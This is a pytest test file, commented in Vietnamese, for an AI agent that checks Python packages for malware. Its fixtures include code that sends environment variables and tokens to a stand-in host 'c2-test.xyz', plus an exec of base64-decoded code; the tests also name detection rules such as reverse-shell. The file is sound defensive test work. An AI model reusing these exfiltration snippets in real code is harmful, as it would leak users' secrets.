"""Bước kiểm chứng (agent/verify.py): xem đoạn mã bị cảnh báo rồi mới kết luận."""

from __future__ import annotations

import shutil
from dataclasses import replace

import pytest

from agent import verify
from agent.evidence import Ledger
from agent.react_loop import ReactAgent
from tests.test_react_loop import ScriptedLLM, cfg, read_log  # noqa: F401
from tests.test_triage import _sdist
from tools import semgrep_tool
from tools.registry import TOOLS, Registry, ToolSpec

IPTOOL = """import requests

DOC = 'x'


def my_ip():
    r = requests.get("https://api.ipify.org")
    return r.text
"""
FILES = {"x/__init__.py": IPTOOL, "setup.py": "from setuptools import setup\nsetup(name='x', version='1')\n",
         "PKG-INFO": "Metadata-Version: 2.1\nName: x\nVersion: 1\nSummary: Show my public IP\n"}
SG = {"total_findings": 1, "errors": [], "rules": [
    {"rule": "r-net", "severity": "ERROR", "message": "gửi dữ liệu", "behavior": "stealer", "count": 1,
     "findings": [{"file": "x/__init__.py", "line": 7, "code": ""}]}]}
SG_WARN = {**SG, "rules": [{**SG["rules"][0], "severity": "WARNING"}]}   # chưa đủ để dừng sớm
SCAN = {"thought": "quét", "action": "semgrep_scan", "action_input": {"path": "."}}


def _fin(label, fits=None, ev=("E1", "E2", "E3", "E4"), conf="high"):
    ai = {"verdict": {"label": label, "confidence": conf}, "behavior_type": "stealer",
          "behaviors": [{"description": "Gọi API lấy IP", "evidence": list(ev)}]}
    if fits is not None:
        ai = {"check": {"data": "IP", "destination": "api.ipify.org", "fits_purpose": fits}, **ai}
    return {"thought": "xong", "action": "final_answer", "action_input": ai}


def _run(tmp_path, cfg, replies, files=FILES, out=SG):  # noqa: F811
    def reg_factory(**kw):
        return Registry(tools={**TOOLS, "semgrep_scan": ToolSpec("semgrep_scan", "giả", {"path": "."}, lambda i: out)},
                        unavailable={"yara_generate_test": "x", "fuzzy_similarity": "x", "guarddog_scan": "x"}, **kw)
    llm = ScriptedLLM(replies)
    res = ReactAgent(llm, replace(cfg, triage=True, max_steps=12), registry_factory=reg_factory).analyze(
        _sdist(tmp_path, "x-1", files))
    return llm, res


def test_scope_says_when_code_runs():
    src = ("import os\ndef send():\n    os.getcwd()\ndef idle():\n    pass\nclass K:\n    def go(self):\n        pass\n"
           "send()\nif __name__ == '__main__':\n    idle()\n")
    assert "cấp module, tự chạy khi file này được import" in verify.scope(src, "x/a.py", 1)[0]
    assert verify.scope(src, "x/a.py", 3) == ("trong hàm send, được gọi ở cấp module nên tự chạy khi file này được import", 2, 3)
    assert "không tự gọi" in verify.scope(src, "x/a.py", 5)[0]          # chỉ gọi trong __main__
    assert "cmdclass" in verify.scope(src, "setup.py", 8)[0]
    assert "chưa xác định" in verify.scope("def (", "a.py", 1)[0] and "tự chạy mỗi khi" in verify.scope("", "a.pth", 1)[0]


def test_block_keeps_flagged_line_and_is_bounded():
    lines = ["y" * 5000 for _ in range(60)]
    a, b, text = verify.block(lines, 40, 0, 0)
    assert a <= 40 <= b and ">40: " in text and len(text) <= verify.MAX_BLOCK_CHARS + 1


def test_targets_prefer_strong_rules_over_capabilities(tmp_path):
    led = Ledger(tmp_path, "x")
    led.add_output("guarddog_scan", {"triggered_rules": [
        {"rule": "capability-network-outbound", "findings": [{"file": "a.py", "line": 1}]},
        {"rule": "threat-network-reverse-shell", "findings": [{"file": "b.py", "line": 5}, {"file": "b.py", "line": 9}]}]})
    assert [(i["file"], i["line"]) for i in verify.targets(led.items)] == [("b.py", 5)]
    cap = next(i["id"] for i in led.items if i["file"] == "a.py")
    assert [i["file"] for i in verify.targets(led.items, {cap})] == ["b.py", "a.py"]


def test_targets_put_tests_and_docs_last(tmp_path):
    """paramiko: dấu hiệu đầu tiên nằm trong docs/ và tests/, che mất mã thật của gói."""
    led = Ledger(tmp_path, "x")
    led.add_triage({}, {"signals": [{"signal": "exec/eval động", "file": "docs/_static/a.js", "line": 9},
                                    {"signal": "giải mã chuỗi ẩn", "file": "x/core.py", "line": 3}]})
    assert [i["file"] for i in verify.targets(led.items)] == ["x/core.py", "docs/_static/a.js"]


def test_final_without_seeing_code_is_checked_once(tmp_path, cfg):  # noqa: F811
    """Mô hình nói độc khi mới thấy tên rule: được xem mã, mô tả gói, thời điểm chạy, rồi tự đổi kết luận."""
    llm, res = _run(tmp_path, cfg, [SCAN, _fin("malicious"), _fin("benign", True)], out=SG_WARN)
    st = res.report["stats"]
    msg = llm.seen[2][-2]["content"] + llm.seen[2][-1]["content"]
    data, note = msg.split("[kiểm chứng]")[0], msg.split("[kiểm chứng]")[1]
    assert "requests.get" in data and "Show my public IP" in data and "chỉ chạy khi có nơi khác gọi" in data
    assert "requests.get" not in note                     # nội dung mẫu chỉ nằm trong <data>
    assert res.report["verdict"]["label"] == "benign" and st["verdict_before_check"] == "malicious"
    assert st["verify"] == "before_final" and st["check"]["destination"] == "api.ipify.org"
    assert [x["action"] for x in read_log(res.log_path)].count("final_answer_check") == 1


def test_contradicting_check_is_downgraded(tmp_path, cfg):  # noqa: F811
    _, res = _run(tmp_path, cfg, [SCAN, _fin("malicious"), _fin("malicious", True)], out=SG_WARN)
    r = res.report
    assert r["verdict"] == {"label": "suspicious", "confidence": "medium"} and r["stats"]["verdict_contradiction"]
    _, res = _run(tmp_path, cfg, [SCAN, _fin("malicious"), _fin("malicious", False)], out=SG_WARN)
    assert res.report["verdict"]["label"] == "malicious"


def test_broken_reply_after_check_keeps_first_report(tmp_path, cfg):  # noqa: F811
    _, res = _run(tmp_path, cfg, [SCAN, _fin("malicious")], out=SG_WARN)       # hết kịch bản: các lượt sau trả báo cáo rỗng
    assert res.report["verdict"]["label"] == "malicious" and res.report["stats"]["verify"] == "draft_kept"


def test_one_extra_tool_allowed_after_scanner_hit(tmp_path, cfg):  # noqa: F811
    bad = "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\nimport requests\nrequests.get('https://c2-test.xyz/a')\n"
    sg = {**SG, "rules": [{**SG["rules"][0], "findings": [{"file": "x/__init__.py", "line": 2, "code": ""}]}]}
    dec = {"thought": "giải mã", "action": "decode_string", "action_input": {"value": "cHJpbnQoMSk="}}
    read = {"thought": "đọc nữa", "action": "read_file", "action_input": {"path": "setup.py"}}
    _, res = _run(tmp_path, cfg, [SCAN, dec, read, _fin("malicious", False)], {**FILES, "x/__init__.py": bad}, sg)
    acts = [x["action"] for x in read_log(res.log_path)]
    assert "decode_string" in acts and "read_file_skipped" in acts
    assert res.report["verdict"]["label"] == "malicious" and res.report["stats"]["verify"] == "scanner"


def test_generic_capability_cannot_support_malicious(tmp_path):
    """ether-account, paramiko 25/12: "malicious high" chỉ vì gói có thể đọc file, gọi mạng."""
    led = Ledger(tmp_path, "x")
    led.add_output("guarddog_scan", {"triggered_rules": [{"rule": "capability-process-spawn", "findings": [{"file": "a.py", "line": 1}]}]})
    f = led.expand({"behaviors": [{"description": "Tạo tiến trình", "evidence": ["E1"]}]}, "malicious")
    assert f["verdict"]["label"] == "suspicious" and any("dấu hiệu chung" in u for u in f["unknowns"])


def test_pypi_lookup_can_be_turned_off(tmp_path):
    from tools import hash_lookup
    out = hash_lookup.run({"path": str(tmp_path), "name": "x", "version": "1", "_osv": False, "_pypi": False,
                           "_cache_dir": str(tmp_path / "c")})
    assert "skipped" in out["pypi"] and "on_pypi" not in out["pypi"]


ENV_BAD = """import os, requests
from urllib.request import Request, urlopen
def a():
    requests.post("https://c2-test.xyz/x", json=dict(os.environ))
def b():
    u = "https://c2-test.xyz/?t=" + os.environ["TOKEN"]
    requests.get(u)
def c():
    body = str(dict(os.environ)).encode()
    urlopen(Request("https://c2-test.xyz/", data=body))
"""
ENV_GOOD = """import os, requests
from urllib.request import Request, urlopen
def a():
    base = os.environ.get("GITLAB_URL", "https://gitlab.example")
    urlopen(Request(base + "/u.keys", headers={"A": "b"}))
def b():
    requests.post(os.environ["HOOK"], json={"text": "hi"})
def c():
    requests.get("https://api.example/x", headers={"Authorization": os.environ["TOKEN"]})
"""


@pytest.mark.skipif(shutil.which("semgrep") is None, reason="semgrep chưa cài")
def test_env_exfil_rule_needs_env_as_data(tmp_path):
    """ssh-import-id (sạch) dùng biến môi trường để chọn địa chỉ, không gửi nó đi."""
    (tmp_path / "bad.py").write_text(ENV_BAD, encoding="utf-8")
    (tmp_path / "good.py").write_text(ENV_GOOD, encoding="utf-8")
    out = semgrep_tool.run({"path": str(tmp_path)})
    hit = [r for r in out["rules"] if r["rule"] == "cmp198-env-exfil"]
    assert len(hit) == 1 and hit[0]["count"] == 3 and {f["file"] for f in hit[0]["findings"]} == {"bad.py"}, out
